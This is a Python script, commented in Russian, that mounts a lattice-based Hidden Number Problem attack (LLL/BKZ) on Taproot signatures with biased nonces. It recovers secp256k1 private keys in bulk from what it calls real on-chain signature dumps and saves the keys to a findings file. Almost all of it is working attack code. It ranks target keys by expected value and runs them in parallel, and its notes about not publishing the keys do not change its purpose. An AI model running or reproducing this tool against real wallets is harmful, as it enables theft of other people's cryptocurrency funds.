#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HNP-восстановление приватных ключей Taproot (BIP-340) по реальным JSONL-выгрузкам.

Формат входа — выгрузка «HNP JSONL» из телефонной лаборатории bc1p, по строке на
key-path подпись:

    {"pubkey":"<x-only, 64 hex>","sig":"<R_x||s, 128 hex>","r":"...","s":"...",
     "m":"<BIP-341 sighash digest, 64 hex>","e":"<BIP-340 challenge mod n, 64 hex>",
     "sighash_type":0,"txid":"...","vin":0,"height":872861,"block_time":...,"annex":false}

Модель смещения нонсов (класс Ledger, arXiv:2612.18307):

    k_eff = 2^b · k' + c,   k' ∈ [0, 2^(256-b))

где c = 0 — нулевой суффикс, c = 1 — общий суффикс 000001 (в него отображается
нечётный R после нормализации BIP-340: n ≡ 1 (mod 2^b)).

Уравнение подписи: s = k_eff + e·d (mod n). После нормировки на 2^(-b):
k'_i ≡ u_i − w_i·d (mod n), u_i = (s_i−c)·2^(-b), w_i = e_i·2^(-b), k'_i < B = 2^(256-b).

Решётка (каноническая, центрированная, размерность m+1):
    row0 = (1, A_2..A_m, 0)                     A_i = w_i·w_1^(-1)
    row_i = (0, …, −n (кол. i), …, 0)           i = 2..m
    rt   = (0, C_2..C_m, K)                     C_i = u_i − A_i·u_1 + (A_i−1)·B/2, K = B/2
Целевой вектор: (a_1..a_m, +K), a_i = k'_i − K ∈ (−K, K]. Кандидаты проверяются
на кривой: d·G == P_x.

Редукция: fpylll (LLL + BKZ-20) → CLI fplll → чистый LLL из lattice_demo.py.

Вывод: findings.jsonl (ключи — НЕ выкладывать публично) + summary.txt без ключей.
Скрипт только восстанавливает ключи и ничего не подписывает и не рассылает.
"""

import argparse
import json
import shutil
import subprocess
import sys
import time
from pathlib import Path

P = 2**256 - 2**32 - 977
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8,
)

ROOT = Path(__file__).resolve().parent.parent


# ------------------------------------------------------------------ secp256k1 --
def point_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and (y1 + y2) % P == 0:
        return None
    if p == q:
        lam = (3 * x1 * x1) * pow(2 * y1, -1, P) % P
    else:
        lam = (y2 - y1) * pow(x2 - x1, -1, P) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)


def point_mul(k, point=G):
    r = None
    while k:
        if k & 1:
            r = point_add(r, point)
        point = point_add(point, point)
        k >>= 1
    return r


def check_key(d: int, pub_x: int) -> bool:
    try:
        return point_mul(d)[0] == pub_x
    except (ValueError, ZeroDivisionError):
        return False


# ------------------------------------------------------------- загрузка данных --
def load_records(path: str):
    recs = []
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                o = json.loads(line)
            except json.JSONDecodeError:
                continue
            if not o.get("pubkey") or not o.get("sig") or not o.get("m") or not o.get("e"):
                continue
            recs.append(o)
    return recs


def group_by_key(recs):
    groups = {}
    for r in recs:
        groups.setdefault(r["pubkey"], []).append(r)
    out = {}
    for k, arr in groups.items():
        arr.sort(key=lambda r: (r.get("height") or 0, r.get("txid") or "", r.get("vin") or 0))
        out[k] = arr
    return out


# ------------------------------------------------------------------- решётка --
def build_lattice(recs, bits: int, suffix: int):
    B = 1 << (256 - bits)
    K = B // 2
    inv2b = pow(1 << bits, -1, N)
    w = [int(r["e"], 16) * inv2b % N for r in recs]
    u = [(int(r["sig"][64:128], 16) - suffix) * inv2b % N for r in recs]
    m = len(recs)
    a1inv = pow(w[0], -1, N)
    A, C = [], []
    for i in range(1, m):
        Ai = w[i] * a1inv % N
        A.append(Ai)
        Ci = (u[i] - Ai * u[0] + (Ai - 1) * K) % N
        C.append(Ci)
    dim = m + 1
    rows = []
    row0 = [0] * dim
    row0[0] = 1
    for i in range(m - 1):
        row0[i + 1] = A[i]
    rows.append(row0)
    for i in range(m - 1):
        r = [0] * dim
        r[i + 1] = -N
        rows.append(r)
    rt = [0] * dim
    for i in range(m - 1):
        rt[i + 1] = C[i]
    rt[dim - 1] = K
    rows.append(rt)
    return {"rows": rows, "w": w, "u": u, "B": B, "K": K, "dim": dim}


def reduce_fpylll(rows, block: int):
    from fpylll import IntegerMatrix, LLL, BKZ

    A = IntegerMatrix.from_matrix(rows)
    try:
        LLL.reduction(A, float_type="mpfr")
    except Exception:
        LLL.reduction(A)
    try:
        par = BKZ.Param(block_size=block, max_loops=8, flags=BKZ.AUTO_ABORT | BKZ.MAX_LOOPS, float_type="mpfr")
        BKZ.reduction(A, par)
    except Exception:
        BKZ.reduction(A, BKZ.Param(block_size=block, max_loops=8))
    return [[A[i, j] for j in range(A.ncols)] for i in range(A.nrows)]


def reduce_fplll_cli(rows, block: int):
    exe = shutil.which("fplll")
    if not exe:
        raise RuntimeError("fplll CLI не найден")
    txt = "\n".join(" ".join(str(x) for x in row) for row in rows)
    for args in (["-a", "bkz", "-b", str(block), "-f", "dd"], ["-a", "lll"]):
        try:
            p = subprocess.run([exe] + args, input=txt, capture_output=True, text=True, timeout=7200)
            if p.returncode == 0 and p.stdout.strip():
                out = [[int(x) for x in line.split()] for line in p.stdout.strip().splitlines() if line.strip()]
                if len(out) == len(rows) and all(len(r) == len(rows[0]) for r in out):
                    return out
        except Exception:
            continue
    raise RuntimeError("fplll CLI не справился")


def reduce_pure(rows, block: int):
    sys.path.insert(0, str(ROOT))
    from lattice_demo import lll as pure_lll

    red = pure_lll(rows)
    out = []
    for row in red:
        out.append([int(x) for x in row])
    return out


def reduce_lattice(rows, solver: str, block: int):
    order = {
        "auto": (reduce_fpylll, reduce_fplll_cli, reduce_pure),
        "fpylll": (reduce_fpylll,),
        "fplll": (reduce_fplll_cli,),
        "pure": (reduce_pure,),
    }[solver]
    last_err = None
    for fn in order:
        try:
            return fn(rows, block)
        except Exception as exc:  # noqa: BLE001
            last_err = exc
    raise RuntimeError(f"ни один редуктор не сработал: {last_err}")


def extract_candidates(reduced, lat, recs):
    """Цель = (a_i, +K); кратчайшие строки базиса с |посл. коорд.| = K."""
    found = []
    dim = lat["dim"]
    K = lat["K"]
    pub_x = int(recs[0]["pubkey"], 16)
    for v in reduced:
        for sgn in (1, -1):
            last = sgn * v[dim - 1]
            if last != K:
                continue
            a1 = sgn * v[0]
            k1p = a1 + K
            if k1p < 0 or k1p >= lat["B"]:
                continue
            d = (lat["u"][0] - k1p) * pow(lat["w"][0], -1, N) % N
            if check_key(d, pub_x):
                found.append(d)
    return found


def lattice_attack(recs, bits_list, suffixes, m_win: int, solver: str, stride: int, blocks, log):
    tried = 0
    t0 = time.time()
    if len(recs) < m_win:
        return None, 0
    step = stride if stride and stride > 0 else m_win
    for block in blocks:
        for bits in bits_list:
            for suffix in suffixes:
                for st in range(0, len(recs) - m_win + 1, step):
                    tried += 1
                    window = recs[st : st + m_win]
                    lat = build_lattice(window, bits, suffix)
                    t1 = time.time()
                    try:
                        reduced = reduce_lattice(lat["rows"], solver, block)
                    except Exception as exc:  # noqa: BLE001
                        log(f"  окно [{st},{st+m_win}) b={bits} c={suffix}: редуктор не сработал ({exc})")
                        continue
                    log(f"  окно [{st},{st+m_win}) b={bits} c={suffix} BKZ-{block}: {len(reduced)}d, редукция {time.time()-t1:.1f} c")
                    for d in extract_candidates(reduced, lat, window):
                        log(f"  ✓ ключ восстановлен (окно {st}, b={bits}, c={suffix}, BKZ-{block}, {time.time()-t0:.1f} c), проверен на кривой")
                        return {"d": d, "bits": bits, "suffix": suffix, "window": st, "block": block}, tried
    return None, tried


def _process_group(pub, arr, bits_list, suffixes, m_win, solver, stride, blocks, min_sigs):
    """Работа с одним ключом: полный перебор гипотез по списку блоков BKZ.
    Возвращает (pub, res|None, log_lines). Вызывается в отдельном процессе."""
    out = []

    def log(s):
        out.append(s)

    try:
        res, tried = lattice_attack(arr, bits_list, suffixes, m_win, solver, stride, blocks, log)
        if res:
            out.append(f"  ✓ {pub[:16]}…: ключ восстановлен ({tried} редукций), проверен на кривой")
        else:
            out.append(f"  ✗ {pub[:16]}…: не восстановлен ({tried} редукций)")
        return pub, res, out
    except Exception as exc:  # noqa: BLE001
        out.append(f"  ! {pub[:16]}…: ошибка {exc}")
        return pub, None, out


# --------------------------------------------------------------------- main --
def main():
    ap = argparse.ArgumentParser(description="HNP-восстановление по реальным JSONL-выгрузкам")
    ap.add_argument("records", help="путь к JSONL (выгрузка лаборатории)")
    ap.add_argument("--bits", default="6", help="смещение нонсов b: число или список 8,7,6")
    ap.add_argument("--suffix", default="auto", help="0 | 1 | auto (оба по очереди)")
    ap.add_argument("--window", default="0", help="окно m подписей (0 = авто: 52/44/37…, all = все подписи одним базисом)")
    ap.add_argument("--stride", type=int, default=0, help="шаг окон (0 = без перекрытия; 1 = все смещения)")
    ap.add_argument("--block", type=int, default=20, help="размер блока BKZ")
    ap.add_argument("--jobs", type=int, default=1, help="параллельных процессов по ключам (Actions: 4)")
    ap.add_argument("--solver", choices=["auto", "fpylll", "fplll", "pure"], default="auto")
    ap.add_argument("--min-sigs", type=int, default=0, help="пропускать ключи с меньшим числом подписей")
    ap.add_argument("--deep", action="store_true",
                    help="тяжёлая фаза BKZ-{block} по ключам, где быстрый BKZ-20 не нашёл (медленно, по умолчанию выкл.)")
    ap.add_argument("--out", default="findings.jsonl", help="файл находок (содержит ключи!)")
    ap.add_argument("--summary", default="summary.txt", help="файл сводки (без ключей)")
    a = ap.parse_args()

    bits_list = [int(x) for x in str(a.bits).split(",") if x.strip()]
    if not bits_list:
        bits_list = [6]
    # быстрый путь: BKZ-20 по всем ключам (самотест: жертва b=6 находится за секунды).
    # Тяжёлая фаза BKZ-{block} — только с --deep.
    blocks = [20] if not a.deep else ([a.block] if a.block <= 20 else [20, a.block])

    win_auto = {6: 52, 7: 44, 8: 37, 9: 34, 10: 31, 11: 28, 12: 26, 13: 24, 14: 22, 16: 20}
    m_win_arg = str(a.window)
    if m_win_arg == "all":
        m_win = None   # полная решётка: все подписи ключа в одном базисе
    else:
        m_win = int(m_win_arg) if m_win_arg != "0" else win_auto.get(min(bits_list), max(16, 256 // max(1, min(bits_list) - 1)))

    recs = load_records(a.records)
    if not recs:
        print("[-] записей не найдено — проверь формат JSONL")
        sys.exit(0)
    groups = group_by_key(recs)
    suffixes = [0, 1] if a.suffix == "auto" else [int(a.suffix)]

    lines = []          # сводка (без ключей)
    findings = []       # полные находки (с ключами)

    def log(s):
        print(s, flush=True)
        lines.append(s)

    log(f"[*] записей: {len(recs)}, ключей: {len(groups)}, окно m={m_win if m_win is not None else 'все подписи'}, b={bits_list}, шаг={a.stride or 'окно'}, суффиксы={suffixes}, solver={a.solver}, блоки BKZ={blocks}, потоков={a.jobs}")
    t0 = time.time()

    # ключи: самые «подписанные» — первыми (выше шанс и ценность находки)
    jobs_list = []
    for pub, arr in groups.items():
        m = len(arr) if m_win is None else min(m_win, len(arr))
        if len(arr) < m or (m_win is None and len(arr) < 10) or (a.min_sigs and len(arr) < a.min_sigs):
            log(f"[ ] {pub[:16]}…: {len(arr)} подписей < окна {m} — пропуск")
            continue
        jobs_list.append((pub, arr, m))
    jobs_list.sort(key=lambda t: -len(t[1]))
    log(f"[*] к работе: {len(jobs_list)} ключ(ей)")

    def collect(pub, res, arr):
        findings.append({
            "pubkey": pub, "privkey": format(res["d"], "064x"),
            "source": "lattice", "bits": res["bits"], "suffix": res["suffix"],
            "window": res["window"], "block": res.get("block"), "sig_count": len(arr), "verified": True,
            "height_min": min(int(x.get("height") or 0) for x in arr),
            "height_max": max(int(x.get("height") or 0) for x in arr),
            "txids": sorted({x.get("txid") for x in arr if x.get("txid")}),
        })

    if a.jobs > 1 and len(jobs_list) > 1:
        import concurrent.futures as _cf
        from concurrent.futures import ProcessPoolExecutor
        with ProcessPoolExecutor(max_workers=a.jobs) as ex:
            futs = {
                ex.submit(_process_group, pub, arr, bits_list, suffixes, m, a.solver, a.stride, blocks, a.min_sigs): (pub, arr)
                for pub, arr, m in jobs_list
            }
            done_n = 0
            for fut in _cf.as_completed(futs):
                pub, arr = futs[fut]
                _, res, out = fut.result()
                done_n += 1
                for s in out:
                    log(s)
                if res:
                    collect(pub, res, arr)
                log(f"[*] обработано {done_n}/{len(futs)}")
    else:
        for pub, arr, m in jobs_list:
            _, res, out = _process_group(pub, arr, bits_list, suffixes, m, a.solver, a.stride, blocks, a.min_sigs)
            for s in out:
                log(s)
            if res:
                collect(pub, res, arr)

    keys_found = sum(1 for f in findings)
    with open(a.out, "w", encoding="utf-8") as f:
        for item in findings:
            f.write(json.dumps(item, ensure_ascii=False) + "\n")
    lines.append(f"\nитог: {keys_found} ключ(ей) из {len(groups)}; полное время {time.time()-t0:.1f} c")
    lines.append(f"находки (содержат ключи) — {a.out}; НЕ публикуй этот файл")
    Path(a.summary).write_text("\n".join(lines) + "\n", encoding="utf-8")
    sys.exit(0)


if __name__ == "__main__":
    main()
